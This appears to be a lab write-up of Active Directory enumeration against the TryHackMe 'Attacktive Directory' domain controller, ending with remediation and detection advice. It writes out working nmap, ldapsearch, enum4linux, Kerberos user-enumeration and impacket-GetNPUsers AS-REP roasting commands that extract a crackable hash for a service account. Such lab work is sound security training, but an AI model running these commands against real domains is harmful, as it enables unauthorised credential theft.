# 05 — Active Directory Enumeration

- **Target:** TryHackMe — Attacktive Directory Domain Controller (`10.48.135.45`, Domain: `spookysec.local`)
- **Attacker:** Kali Linux via TryHackMe OpenVPN (or TryHackMe AttackBox)
- **TryHackMe Reference (Verified):**
  - [Attacktive Directory](https://tryhackme.com/room/attacktivedirectory)

---

## Step 1: Lab Connection & Nmap AD Port Discovery (`-sC -sV`)

- **Command:** `nmap -Pn -sC -sV -p 53,88,135,139,389,445,464,636,3268,3389 10.48.135.45`
- **Screenshot:** ![Nmap Active Directory Port Scan](../screenshots/05-active-directory/01-nmap-ad-ports.jpg)
- **Output Summary:**
  - All **10 core Active Directory ports** are open (`53` DNS, `88` Kerberos, `135` MSRPC, `139/445` SMB, `389/636/3268` LDAP/LDAPS/Global Catalog, `464` kpasswd5, `3389` RDP).
  - **LDAP (`389` & `3268`)** disclosed: `Domain: spookysec.local`, `Site: Default-First-Site-Name`.
  - **RDP SSL Certificate (`3389`)** disclosed FQDN: **`AttacktiveDirectory.spookysec.local`** (`Host: ATTACKTIVEDIREC`, `OS: Windows`).
  - **SMB Security Mode:** **`3.1.1 — Message signing enabled and required`** (contrasts sharply with Metasploitable 2's SMBv1 with signing disabled).
- **Findings:** Confirmed the target is a **Windows Active Directory Domain Controller** for domain **`spookysec.local`** (`AttacktiveDirectory.spookysec.local`) with modern SMBv3.1.1 signing enforced, indicating SMB relay is mitigated and directing enumeration toward LDAP, SMB, and Kerberos (`88/tcp`).

---

## Step 2: Domain, SMB & LDAP Enumeration (`ldapsearch`, `enum4linux`, `smbclient`)

- **Commands:**
  ```bash
  ldapsearch -x -H ldap://10.48.135.45 -s base namingcontexts defaultNamingContext dnsHostName
  enum4linux -n -o 10.48.135.45
  smbclient -L //10.48.135.45 -N
  ```
- **Screenshots:**
  - ![AD LDAP RootDSE Enumeration](../screenshots/05-active-directory/02a-ad-ldap-rootdse.jpg)
  - ![AD enum4linux and smbclient Output](../screenshots/05-active-directory/02b-ad-enum4linux-smb.jpg)
- **Output Summary:**
  - **LDAP RootDSE (`389/tcp`, `result: 0 Success`):** Confirmed `dnsHostName: AttacktiveDirectory.spookysec.local`, `defaultNamingContext: DC=spookysec,DC=local`, plus `Configuration`, `Schema`, `DomainDnsZones`, and `ForestDnsZones` partitions.
  - **`enum4linux`:** Discovered NetBIOS **`Domain Name: THM-AD`**, **`Domain Sid: S-1-5-21-3591857110-2884097990-301047963`**, and confirmed the host is a domain member (not a workgroup), while `srvsvc` RPC enumeration returned `NT_STATUS_ACCESS_DENIED`.
  - **`smbclient -L -N`:** Returned no visible shares for anonymous users and rejected legacy SMB1 (`NT_STATUS_IO_TIMEOUT`).
- **Findings:** Unauthenticated LDAP RootDSE and `enum4linux` disclosed the full AD naming hierarchy (`THM-AD` / `DC=spookysec,DC=local`) and Domain SID, while restricted anonymous SMB/RPC shares motivated pivoting to **Kerberos (`88/tcp`)** for domain user discovery.

---

## Step 3: Kerberos User Enumeration (`krb5-enum-users`)

- **Commands:**
  ```bash
  printf "administrator\nguest\nkrbtgt\nsvc-admin\nbackup\njames\nrobin\ndarkstar\nparadox\nalice\nbob\ntestuser\n" > ad_users.txt
  nmap -p 88 --script krb5-enum-users --script-args krb5-enum-users.realm='spookysec.local',userdb=ad_users.txt 10.48.135.45
  ```
- **Screenshot:** ![Kerberos Active Directory User Enumeration](../screenshots/05-active-directory/03-kerberos-user-enum.jpg)
- **Output Summary:**
  - Completed in **`1.29 seconds`** against `88/tcp` (`kerberos-sec`) without credentials or triggering account lockouts.
  - **7 valid Active Directory principals discovered** (out of 12 candidates):
    - `administrator@spookysec.local`
    - `svc-admin@spookysec.local` *(high-value service/admin account)*
    - `backup@spookysec.local` *(high-value backup account)*
    - `james@spookysec.local`, `robin@spookysec.local`, `darkstar@spookysec.local`, `paradox@spookysec.local`
  - Nonexistent/disabled candidates (`alice`, `bob`, `testuser`, `guest`, `krbtgt`) were cleanly filtered out.
- **Findings:** Even with anonymous SMB/RPC user listing disabled, Kerberos `AS-REQ` responses allowed rapid, unauthenticated validation of active domain accounts — identifying prime targets (`svc-admin`, `backup`) for further Active Directory security checks.

---

## Step 4: AS-REP Roasting Enumeration (`impacket-GetNPUsers`)

- **Command:** `impacket-GetNPUsers spookysec.local/ -usersfile ad_users.txt -format hashcat -dc-ip 10.48.135.45 -no-pass`
- **Screenshot:** ![AS-REP Roasting Hash Extraction](../screenshots/05-active-directory/04-asrep-roasting.jpg)
- **Output Summary:**
  - **`svc-admin@SPOOKYSEC.LOCAL`** has **`UF_DONT_REQUIRE_PREAUTH`** enabled — the Domain Controller immediately returned an unauthenticated Kerberos 5 AS-REP hash (`$krb5asrep$23$svc-admin@SPOOKYSEC.LOCAL:...`, RC4-HMAC / Hashcat mode `18200`) suitable for offline password auditing.
  - Other valid accounts (`administrator`, `backup`, `james`, `robin`, `darkstar`, `paradox`) properly enforced pre-authentication (`doesn't have UF_DONT_REQUIRE_PREAUTH set`).
  - Built-in disabled accounts (`guest`, `krbtgt`) returned `KDC_ERR_CLIENT_REVOKED`, while nonexistent users (`alice`, `bob`, `testuser`) returned `KDC_ERR_C_PRINCIPAL_UNKNOWN`.
- **Findings:** Confirmed a **High/Critical** Active Directory misconfiguration (AS-REP Roasting on privileged service account `svc-admin`), demonstrating how combining unauthenticated LDAP, Kerberos user enumeration, and `GetNPUsers` exposes domain credentials even when SMBv1 and anonymous SMB shares are locked down.

---

## Summary & Key Takeaways

### Active Directory Enumeration Evidence Matrix (`10.48.135.45` / `spookysec.local`)

| Technique / Tool | Command | Key Findings | Security Risk |
| :--- | :--- | :--- | :--- |
| **Nmap AD Port Scan** | `nmap -Pn -sC -sV -p 53,88,135,139,389,445,464,636,3268,3389 10.48.135.45` | All 10 AD DC ports open; Domain `spookysec.local`; FQDN `AttacktiveDirectory.spookysec.local`; **SMBv3.1.1 signing required** | Informational — maps full AD Domain Controller surface |
| **LDAP RootDSE & `enum4linux`** | `ldapsearch -x -H ldap://10.48.135.45 -s base ...` & `enum4linux -n -o 10.48.135.45` | `defaultNamingContext: DC=spookysec,DC=local`; NetBIOS Domain **`THM-AD`**; Domain SID `S-1-5-21-3591857110-2884097990-301047963`; anonymous SMB shares/RPC restricted | Low — standard AD directory metadata disclosure |
| **Kerberos User Enumeration** | `nmap -p 88 --script krb5-enum-users ... 10.48.135.45` | Validated **7 active domain principals** (`administrator`, `svc-admin`, `backup`, `james`, `robin`, `darkstar`, `paradox`) in `1.29 s` with zero lockouts | Medium — unauthenticated domain username disclosure |
| **AS-REP Roasting (`GetNPUsers`)** | `impacket-GetNPUsers spookysec.local/ -usersfile ad_users.txt -format hashcat -dc-ip 10.48.135.45 -no-pass` | Extracted `$krb5asrep$23$` Kerberos hash for **`svc-admin@SPOOKYSEC.LOCAL`** (`UF_DONT_REQUIRE_PREAUTH` enabled) | High/Critical — offline credential compromise of service admin account |

### Defensive Remediation Recommendations
1. **Enforce Kerberos Pre-Authentication:** Audit all AD accounts (`Get-ADUser -Filter {DoesNotRequirePreAuth -eq $true}`) and uncheck *"Do not require Kerberos preauthentication"* — especially on privileged/service accounts like `svc-admin`.
2. **Use Strong Service Account Passwords / gMSA:** Migrate service accounts to Group Managed Service Accounts (gMSA) or enforce long, high-entropy passwords (>25 characters) and AES-256 Kerberos encryption instead of RC4 (`etype 23`).
3. **Monitor Kerberos Events (SIEM):** Alert on anomalous volumes of Event ID `4768` (TGT requests — especially RC4 encryption type `0x17` and pre-auth failures) to detect Kerberos user enumeration and AS-REP Roasting.
